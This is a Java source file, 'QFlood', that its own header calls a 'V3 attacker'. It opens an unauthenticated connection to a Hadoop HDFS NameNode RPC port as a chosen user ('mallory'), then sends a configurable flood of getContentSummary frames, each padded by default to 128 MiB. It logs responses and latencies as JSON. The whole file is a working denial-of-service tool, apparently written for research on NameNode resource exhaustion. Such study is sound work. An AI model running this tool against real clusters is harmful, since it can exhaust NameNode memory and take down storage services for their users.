import java.io.*;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.atomic.AtomicLong;
import org.apache.hadoop.thirdparty.protobuf.ByteString;
import org.apache.hadoop.thirdparty.protobuf.CodedOutputStream;
import org.apache.hadoop.thirdparty.protobuf.Message;
import org.apache.hadoop.ipc.protobuf.RpcHeaderProtos.*;
import org.apache.hadoop.ipc.protobuf.IpcConnectionContextProtos.*;
import org.apache.hadoop.ipc.protobuf.ProtobufRpcEngine2Protos.RequestHeaderProto;
import org.apache.hadoop.hdfs.protocol.proto.ClientNamenodeProtocolProtos.*;

/**
 * V3 attacker (design §2.5), adapted from U6's PipeList: plain java.net.Socket, frames built with Hadoop's own
 * generated protobuf classes. One TCP connection to the NameNode client RPC port: connection header (hrpc, 9, 0, 0 =
 * auth NONE), connection-context frame (callId -3, effectiveUser --user), then --n call frames, each: 4-byte length L,
 * delimited RpcRequestHeaderProto{RPC_PROTOCOL_BUFFER, RPC_FINAL_PACKET, callId=i, clientId, retryCount=0},
 * delimited RequestHeaderProto{getContentSummary, ClientProtocol, 1}, delimited GetContentSummaryRequestProto{path},
 * then zero padding up to exactly L bytes (from one reused 1 MiB zero buffer).
 *   --len L    frame length (default 134217728); 0 = no padding (the minimal frame)
 *   --rate r   frames/s (0 = as fast as the socket accepts)
 *   --hold s   after the writer ends, wait up to s seconds (or until --close-file exists, or all responses read
 *              when --exit-when-done is given), then close
 * A reader thread consumes every response (4-byte length + body) and logs callId, status, directoryCount and latency
 * (receive time minus the frame's send-end time). One JSON line per event on stdout, epoch ms in "t".
 */
public class QFlood {
  static final PrintStream out = System.out;
  static synchronized void log(String ev, String kv) {
    out.println("{\"t\":" + System.currentTimeMillis() + ",\"ev\":\"" + ev + "\"" + (kv.isEmpty() ? "" : "," + kv) + "}");
    out.flush();
  }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int i = 0; i < a.length; i++) {
      if (a[i].equals("--exit-when-done")) { o.put("ewd", "1"); continue; }
      o.put(a[i].substring(2), a[++i]);
    }
    final String host = o.get("host"); final int port = Integer.parseInt(o.getOrDefault("port", "8020"));
    final String path = o.getOrDefault("path", "/user/mallory/t");
    final int n = Integer.parseInt(o.get("n"));
    final int len = Integer.parseInt(o.getOrDefault("len", "134217728"));
    final double rate = Double.parseDouble(o.getOrDefault("rate", "0"));
    final long hold = Long.parseLong(o.getOrDefault("hold", "600"));
    final String closeFile = o.getOrDefault("close-file", "");
    final String user = o.getOrDefault("user", "mallory");
    final boolean ewd = o.containsKey("ewd");
    final String proto = "org.apache.hadoop.hdfs.protocol.ClientProtocol";

    byte[] cid = new byte[16]; new SecureRandom().nextBytes(cid);
    final ByteString clientId = ByteString.copyFrom(cid);
    ByteArrayOutputStream cb = new ByteArrayOutputStream();
    RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(-3).setClientId(clientId)
        .setRetryCount(-1).build().writeDelimitedTo(cb);
    IpcConnectionContextProto.newBuilder().setProtocol(proto)
        .setUserInfo(UserInformationProto.newBuilder().setEffectiveUser(user)).build().writeDelimitedTo(cb);
    byte[] ctxBody = cb.toByteArray();

    final RequestHeaderProto rh = RequestHeaderProto.newBuilder().setMethodName("getContentSummary")
        .setDeclaringClassProtocolName(proto).setClientProtocolVersion(1).build();
    final GetContentSummaryRequestProto req = GetContentSummaryRequestProto.newBuilder().setPath(path).build();
    final byte[] zeros = new byte[1 << 20];

    final Socket s = new Socket();
    s.connect(new InetSocketAddress(host, port), 10000);
    final int body0 = callBody(clientId, rh, req, 0).length;
    log("start", "\"host\":\"" + host + "\",\"port\":" + port + ",\"path\":\"" + path + "\",\"n\":" + n + ",\"len\":" + len
        + ",\"rate\":" + rate + ",\"user\":\"" + user + "\",\"call_body_bytes\":" + body0 + ",\"lport\":" + s.getLocalPort()
        + ",\"sndbuf\":" + s.getSendBufferSize() + ",\"rcvbuf\":" + s.getReceiveBufferSize());
    final OutputStream os = new BufferedOutputStream(s.getOutputStream(), 1 << 16);
    final DataOutputStream dos = new DataOutputStream(os);
    os.write(new byte[] {'h', 'r', 'p', 'c', 9, 0, 0});
    dos.writeInt(ctxBody.length); os.write(ctxBody); os.flush();

    final ConcurrentHashMap<Integer, Long> sentAt = new ConcurrentHashMap<>();
    final AtomicLong sent = new AtomicLong(); final AtomicLong recvd = new AtomicLong();
    final long[] okErr = new long[2];
    Thread reader = new Thread(() -> {
      try {
        DataInputStream in = new DataInputStream(new BufferedInputStream(s.getInputStream(), 1 << 16));
        while (true) {
          int rl = in.readInt(); byte[] body = new byte[rl]; in.readFully(body);
          long now = System.currentTimeMillis();
          ByteArrayInputStream bi = new ByteArrayInputStream(body);
          RpcResponseHeaderProto h = RpcResponseHeaderProto.parseDelimitedFrom(bi);
          String extra;
          if (h.getStatus() == RpcResponseHeaderProto.RpcStatusProto.SUCCESS) {
            okErr[0]++;
            GetContentSummaryResponseProto r = GetContentSummaryResponseProto.parseDelimitedFrom(bi);
            extra = ",\"dirs\":" + r.getSummary().getDirectoryCount() + ",\"files\":" + r.getSummary().getFileCount();
          } else {
            okErr[1]++;
            extra = ",\"error\":\"" + h.getExceptionClassName() + "\",\"msg\":\""
                + String.valueOf(h.getErrorMsg()).replace('"', '\'').replace('\n', ' ') + "\"";
          }
          Long st = sentAt.get(h.getCallId());
          long c = recvd.incrementAndGet();
          log("resp", "\"callId\":" + h.getCallId() + ",\"status\":\"" + h.getStatus() + "\",\"bytes\":" + (rl + 4)
              + ",\"lat_ms\":" + (st == null ? -1 : now - st) + ",\"n\":" + c + extra);
        }
      } catch (Throwable e) {
        log("recv_end", "\"count\":" + recvd.get() + ",\"ok\":" + okErr[0] + ",\"err\":" + okErr[1] + ",\"why\":\""
            + e.getClass().getName() + ": " + String.valueOf(e.getMessage()).replace('"', '\'') + "\"");
      }
    });
    reader.setDaemon(true); reader.start();

    Thread writer = new Thread(() -> {
      long t0 = System.currentTimeMillis();
      try {
        for (int i = 0; i < n; i++) {
          if (rate > 0) {
            long due = t0 + (long) (i * 1000.0 / rate);
            long w = due - System.currentTimeMillis();
            if (w > 0) Thread.sleep(w);
          }
          long ts = System.currentTimeMillis();
          byte[] b = callBody(clientId, rh, req, i);
          int L = len == 0 ? b.length : len;
          dos.writeInt(L);
          os.write(b);
          long pad = (long) L - b.length;
          while (pad > 0) { int k = (int) Math.min(pad, zeros.length); os.write(zeros, 0, k); pad -= k; }
          os.flush();
          long te = System.currentTimeMillis();
          sentAt.put(i, te);
          sent.set(i + 1);
          log("sent", "\"i\":" + i + ",\"start\":" + ts + ",\"L\":" + L);
        }
        log("sent_done", "\"sent\":" + sent.get() + ",\"ms\":" + (System.currentTimeMillis() - t0));
      } catch (Throwable e) {
        log("send_error", "\"sent\":" + sent.get() + ",\"err\":\"" + e.getClass().getName() + ": "
            + String.valueOf(e.getMessage()).replace('"', '\'') + "\"");
      }
    });
    writer.setDaemon(true); writer.start();

    long tEnd = Long.MAX_VALUE;
    while (true) {
      if (!closeFile.isEmpty() && new File(closeFile).exists()) { log("close_file_seen", "\"sent\":" + sent.get()); break; }
      if (!writer.isAlive() && tEnd == Long.MAX_VALUE) tEnd = System.currentTimeMillis() + hold * 1000;
      if (ewd && !writer.isAlive() && recvd.get() >= sent.get()) { log("all_received", "\"sent\":" + sent.get()); break; }
      if (!reader.isAlive() && !writer.isAlive()) { log("both_ended", "\"sent\":" + sent.get()); break; }
      if (System.currentTimeMillis() > tEnd) { log("hold_end", "\"sent\":" + sent.get()); break; }
      Thread.sleep(100);
    }
    log("end", "\"sent\":" + sent.get() + ",\"received\":" + recvd.get() + ",\"ok\":" + okErr[0] + ",\"err\":" + okErr[1]);
    try { s.close(); } catch (IOException e) { }
    System.exit(0);
  }

  static byte[] callBody(ByteString clientId, RequestHeaderProto rh, GetContentSummaryRequestProto req, int callId)
      throws IOException {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    RpcRequestHeaderProto.newBuilder().setRpcKind(RpcKindProto.RPC_PROTOCOL_BUFFER)
        .setRpcOp(RpcRequestHeaderProto.OperationProto.RPC_FINAL_PACKET).setCallId(callId).setClientId(clientId)
        .setRetryCount(0).build().writeDelimitedTo(b);
    rh.writeDelimitedTo(b);
    req.writeDelimitedTo(b);
    return b.toByteArray();
  }
}
